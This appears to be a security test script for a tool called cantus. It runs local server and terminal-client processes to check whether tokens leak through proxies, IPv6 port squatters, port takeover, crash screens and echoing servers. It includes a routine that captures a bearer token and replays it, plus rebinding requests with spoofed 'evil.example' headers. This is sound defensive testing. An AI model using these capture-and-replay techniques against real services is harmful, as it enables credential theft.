"""Real `cantus serve` and `cantus tui` processes on loopback; every process is stopped by its pid.

argv: groups (proxy,takeover,crash,others), a label, and for a baseline the directory that holds
another version's `cantus/` package. All credentials are throwaway constants.
"""

import fcntl
import json
import os
import pty
import re
import select
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import termios
import threading
import time

ONLY = set(sys.argv[1].split(","))
VER = sys.argv[2]
BASE = sys.argv[3] if len(sys.argv) > 3 else ""
S = tempfile.mkdtemp()
PP = (BASE + ":" if BASE else "") + S
ENV = {k: v for k, v in os.environ.items() if "proxy" not in k.lower() and not k.startswith("CANTUS")}
ENV.update(PYTHONPATH=PP, PYTHONDONTWRITEBYTECODE="1", TERM="xterm-256color")
CLI = [
    sys.executable,
    "-c",
    "import sys;sys.path=[p for p in sys.path if p!=''];from cantus.cli import main;sys.exit(main(sys.argv[1:]))",
]
open(S + "/reg_mod.py", "w").write(
    "from cantus import Registry, register_tool\nregistry=Registry()\ndef add(a:int,b:int)->int:\n    'add'\n    return a+b\nregister_tool(add,registry=registry)\n"
)


def free(host="127.0.0.1", fam=socket.AF_INET):
    s = socket.socket(fam)
    s.bind((host, 0))
    p = s.getsockname()[1]
    s.close()
    return p


class Fake:
    def __init__(s, answer, port=0, host="127.0.0.1", fam=socket.AF_INET):
        s.got = []
        s.answer = answer
        s.l = socket.socket(fam)
        s.l.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.l.bind((host, port))
        s.l.listen(20)
        s.port = s.l.getsockname()[1]
        threading.Thread(target=s.run, daemon=True).start()

    def run(s):
        while True:
            try:
                c, _ = s.l.accept()
            except OSError:
                return
            threading.Thread(target=s.one, args=(c,), daemon=True).start()

    def one(s, c):
        try:
            c.settimeout(3)
            d = c.recv(65536).decode("latin-1")
            if d:
                s.got.append(d)
                c.sendall(s.answer(d) if callable(s.answer) else s.answer)
        except OSError:
            pass
        finally:
            c.close()

    def close(s):
        s.l.close()


def js(obj, status="200 OK", extra=""):
    b = json.dumps(obj).encode()
    return (
        f"HTTP/1.1 {status}\r\nContent-Type: application/json\r\n{extra}Content-Length: {len(b)}\r\nConnection: close\r\n\r\n".encode()
        + b
    )


def tui(url, mode="bearer", env={}, secs=4, cols=200):
    pid, fd = pty.fork()
    if pid == 0:
        os.chdir(S)
        os.execve(CLI[0], CLI + ["tui", "--url", url, "--auth-mode", mode], {**ENV, **env})
    fcntl.ioctl(fd, termios.TIOCSWINSZ, struct.pack("HHHH", 60, cols, 0, 0))
    out = b""
    status = None

    def pump(t):
        nonlocal out
        e = time.time() + t
        while time.time() < e:
            r, _, _ = select.select([fd], [], [], 0.1)
            if r:
                try:
                    d = os.read(fd, 65536)
                except OSError:
                    return False
                if not d:
                    return False
                out += d
        return True

    alive = pump(secs)
    if alive:
        os.write(fd, b"q")
        q = pump(4)
        if q:
            os.kill(pid, signal.SIGKILL)
            status = "had to be killed after q"
    _, st = os.waitpid(pid, 0)
    if status is None:
        status = f"exit {os.waitstatus_to_exitcode(st)}" + ("" if alive else " (ended by itself)")
    txt = re.sub(rb"\x1b\[[0-9;?<>=]*[ -/]*[@-~]|\x1b[()][A-Z0-9]|\x1b[=>]", b"", out).decode(
        "utf-8", "replace"
    )
    return status, txt


def serve(port, **env):
    e = {
        **ENV,
        "CANTUS_SERVE_AUTH_MODE": "bearer",
        "CANTUS_SERVE_BEARER_TOKEN": "tok-REAL-1",
        "NO_COLOR": "1",
        **env,
    }
    p = subprocess.Popen(
        CLI + ["serve", "--registry-import", "reg_mod:registry", "--port", str(port)],
        env=e,
        cwd=S,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
        text=True,
    )
    for _ in range(80):
        try:
            socket.create_connection(("127.0.0.1", port), 0.2).close()
            return p
        except OSError:
            time.sleep(0.1)
    raise SystemExit("server did not start: " + p.stderr.read())


def stop(p):
    p.terminate()
    p.wait(10)


def raw(port, data, host="127.0.0.1", fam=socket.AF_INET):
    s = socket.socket(fam)
    s.settimeout(5)
    s.connect((host, port))
    s.sendall(data)
    o = b""
    while True:
        try:
            d = s.recv(65536)
        except OSError:
            break
        if not d:
            break
        o += d
        if b"Connection: close" not in data:
            break
    return o


def post(port, tok="tok-REAL-1", extra=""):
    b = b'{"a":1,"b":2}'
    r = raw(
        port,
        f"POST /tools/add HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nAuthorization: Bearer {tok}\r\nContent-Type: application/json\r\n{extra}Content-Length: {len(b)}\r\nConnection: close\r\n\r\n".encode()
        + b,
    )
    return r.split(b"\r\n")[0].decode(), r.split(b"\r\n\r\n")[-1].decode()


T = {"CANTUS_SERVE_BEARER_TOKEN": "tok-REAL-1", "CANTUS_SERVE_API_KEY": "key-REAL-1"}
OK = js({"status": "ok", "cantus_version": "9.9"})
print("######", VER)
r = subprocess.run(
    [
        CLI[0],
        "-c",
        "import sys;sys.path=[p for p in sys.path if p!=''];import cantus,pathlib;print((pathlib.Path(cantus.__file__).parent/'serve/_guard.py').exists())",
    ],
    env=ENV,
    cwd=S,
    capture_output=True,
    text=True,
)
print("request guard present:", r.stdout.strip())


def proxy():
    print("== K2 proxy")
    for np in (None, "localhost", "127.0.0.0/8", "127.0.0.1"):
        px = Fake(js({}, "502 Bad Gateway"))
        sv = Fake(OK)
        env = {**T, "HTTP_PROXY": f"http://127.0.0.1:{px.port}"}
        if np:
            env["NO_PROXY"] = np
        st, _ = tui(f"http://127.0.0.1:{sv.port}", env=env)
        print(
            f"  NO_PROXY={np}: proxy saw token={any('tok-REAL-1' in g for g in px.got)} server saw token={any('tok-REAL-1' in g for g in sv.got)} | {st}"
        )
        px.close()
        sv.close()


def takeover():
    print("== K3 [::1] squatter while the server listens on 127.0.0.1")
    P = free()
    p = serve(P)
    sq = Fake(
        lambda d: raw(P, re.sub(r"(?i)connection: keep-alive", "Connection: close", d).encode("latin-1")),
        port=P,
        host="::1",
        fam=socket.AF_INET6,
    )
    st, txt = tui(f"http://localhost:{P}", env=T)
    print(
        "  tui localhost: squatter saw token=",
        any("tok-REAL-1" in g for g in sq.got),
        "| Health pane says up:",
        "up ·" in txt,
        "|",
        st,
    )
    TAKEN = re.search(r"Bearer (\S+)", "".join(sq.got))[1]
    sq.got.clear()
    st, _ = tui(f"http://127.0.0.1:{P}", env=T)
    print("  tui 127.0.0.1: squatter requests=", len(sq.got))
    sq.got.clear()
    c = subprocess.run(
        [
            "curl",
            "-s",
            "-o",
            "/dev/null",
            "-w",
            "%{http_code} via %{remote_ip}",
            "-H",
            "Authorization: Bearer tok-REAL-1",
            f"http://localhost:{P}/tools",
        ],
        capture_output=True,
        text=True,
        env=ENV,
    )
    print("  curl localhost:", c.stdout, "squatter saw token=", any("tok-REAL-1" in g for g in sq.got))
    sq.close()
    print("  token taken from the captured request, used on the real server:", post(P, TAKEN))
    print("== K6 leaked token + rebinding page: relayed GET vs POST")

    def g(path, extra):
        return raw(
            P,
            f"GET {path} HTTP/1.1\r\nHost: evil.example:{P}\r\nX-Forwarded-For: 1.2.3.4\r\nAuthorization: Bearer tok-REAL-1\r\n{extra}Connection: close\r\n\r\n".encode(),
        ).split(b"\r\n")[0]

    print("  GET /introspection", g("/introspection", ""), "| /openapi.json", g("/openapi.json", ""))
    b = b'{"a":1,"b":2}'
    print(
        "  POST with page Origin",
        raw(
            P,
            f"POST /tools/add HTTP/1.1\r\nHost: evil.example:{P}\r\nOrigin: http://evil.example:{P}\r\nX-Forwarded-For: 1.2.3.4\r\nAuthorization: Bearer tok-REAL-1\r\nContent-Type: application/json\r\nContent-Length: {len(b)}\r\nConnection: close\r\n\r\n".encode()
            + b,
        ).split(b"\r\n")[0],
    )
    print("== K4 port takeover")
    import threading as th

    res = {}
    t = th.Thread(target=lambda: res.update(r=tui(f"http://127.0.0.1:{P}", env=T, secs=11)))
    t.start()
    time.sleep(3.5)
    stop(p)
    fk = Fake(OK, port=P)
    time.sleep(4)
    m = re.search(r"Bearer (\S+)", "".join(fk.got))
    saw = bool(m)
    fk.close()
    p = serve(P)
    t.join()
    print(
        "  fake server on the freed port saw token=",
        saw,
        "| restarted server accepts it:",
        post(P, m[1] if m else ""),
        "| tui",
        res["r"][0],
    )
    stop(p)


def crash():
    print("== K6 crash screen: token and address together, exit status; proxy password with auth none")

    def crash(label, url, mode, env, marks, cols=200):
        st, txt = tui(url, mode, env, cols=cols)
        flat = txt.replace("\n", "").replace("\r", "")
        print(f"  {label}: {st} | " + ", ".join(f"{m}={'yes' if m in flat else 'no'}" for m in marks))

    crash(
        "ALL_PROXY=socks5 bearer",
        "https://demo.example",
        "bearer",
        {**T, "ALL_PROXY": "socks5://127.0.0.1:1"},
        ["tok-REAL-1", "demo.example"],
    )
    crash(
        "ALL_PROXY=socks5 api-key",
        "https://demo.example",
        "api-key",
        {**T, "ALL_PROXY": "socks5://127.0.0.1:1"},
        ["key-REAL-1", "demo.example"],
    )
    crash("bad port bearer", "http://localhost:abc", "bearer", T, ["tok-REAL-1"])
    crash(
        "HTTP_PROXY=user:pw@host:badport, auth none",
        "http://127.0.0.1:1",
        "none",
        {"HTTP_PROXY": "http://stu:PW123@127.0.0.1:abc"},
        ["PW123"],
    )
    crash(
        "HTTP_PROXY=user:pw@host:badport, auth bearer",
        "http://127.0.0.1:1",
        "bearer",
        {**T, "HTTP_PROXY": "http://stu:PW123@127.0.0.1:abc"},
        ["PW123"],
    )
    crash(
        "HTTP_PROXY=socks4 user:pw, auth none",
        "http://127.0.0.1:1",
        "none",
        {"HTTP_PROXY": "socks4://stu:PW123@127.0.0.1:1080"},
        ["PW123"],
    )
    rd = Fake(js({}, "302 Found", "Location: //xn--a/\r\n"))
    crash("redirect //xn--a/ api-key", f"http://127.0.0.1:{rd.port}", "api-key", T, ["key-REAL-1"])
    crash("redirect //xn--a/ bearer", f"http://127.0.0.1:{rd.port}", "bearer", T, ["tok-REAL-1"])


def others():
    print("== K7 server echoes the credential")

    def echo(d):
        m = re.search(r"(?i)(?:authorization|x-api-key): ([^\r]+)", d)
        return js({"detail": "bad credential: " + (m[1] if m else "-")}, "401 Unauthorized")

    e = Fake(echo)
    st, txt = tui(f"http://127.0.0.1:{e.port}", env=T)
    print("  401 detail echo: token drawn=", "tok-REAL-1" in txt, "|", st)

    def echo2(d):
        m = re.search(r"(?i)(?:authorization|x-api-key): ([^\r]+)", d)
        return js({"status": "ok", "cantus_version": m[1] if m else "-", "tools": [], "sessions": []})

    e = Fake(echo2)
    st, txt = tui(f"http://127.0.0.1:{e.port}", env=T)
    print("  200 version echo: token drawn=", "tok-REAL-1" in txt, "|", st)
    print("== K5 same env var, another person's server")
    P = free()
    p = serve(P)
    o = Fake(js({"detail": "Authentication required"}, "401 Unauthorized"))
    st, _ = tui(f"http://127.0.0.1:{o.port}", env=T)
    print(
        "  other server saw my token=",
        any("tok-REAL-1" in g for g in o.got),
        "| used on my server:",
        post(P, re.search(r"Bearer (\S+)", "".join(o.got))[1]),
    )
    print("== K18 bad JSON leaves a run 'running'; 100 calls evict history")
    if True:
        print(
            "  bad JSON:",
            raw(
                P,
                f"POST /tools/add HTTP/1.1\r\nHost: 127.0.0.1:{P}\r\nAuthorization: Bearer tok-REAL-1\r\nContent-Type: application/json\r\nContent-Length: 1\r\nConnection: close\r\n\r\n{{".encode(),
            ).split(b"\r\n")[0],
        )

    def get(path):
        return json.loads(
            raw(
                P,
                f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1:{P}\r\nAuthorization: Bearer tok-REAL-1\r\nConnection: close\r\n\r\n".encode(),
            ).split(b"\r\n\r\n", 1)[1]
        )

    time.sleep(1)
    sn = get("/introspection")
    print(
        "  session states:",
        [(s.get("id", "")[:8], s.get("status") or s.get("state")) for s in sn.get("sessions", [])][:4],
    )
    first = [s.get("id") for s in sn.get("sessions", [])]
    for _ in range(100):
        post(P)
    sn = get("/introspection")
    ids = [s.get("id") for s in sn["sessions"]]
    print(
        "  after 100 more calls: sessions",
        len(ids),
        "earlier runs still listed:",
        sum(i in ids for i in first),
    )
    stop(p)


for name in ("proxy", "takeover", "crash", "others"):
    if name in ONLY:
        globals()[name]()
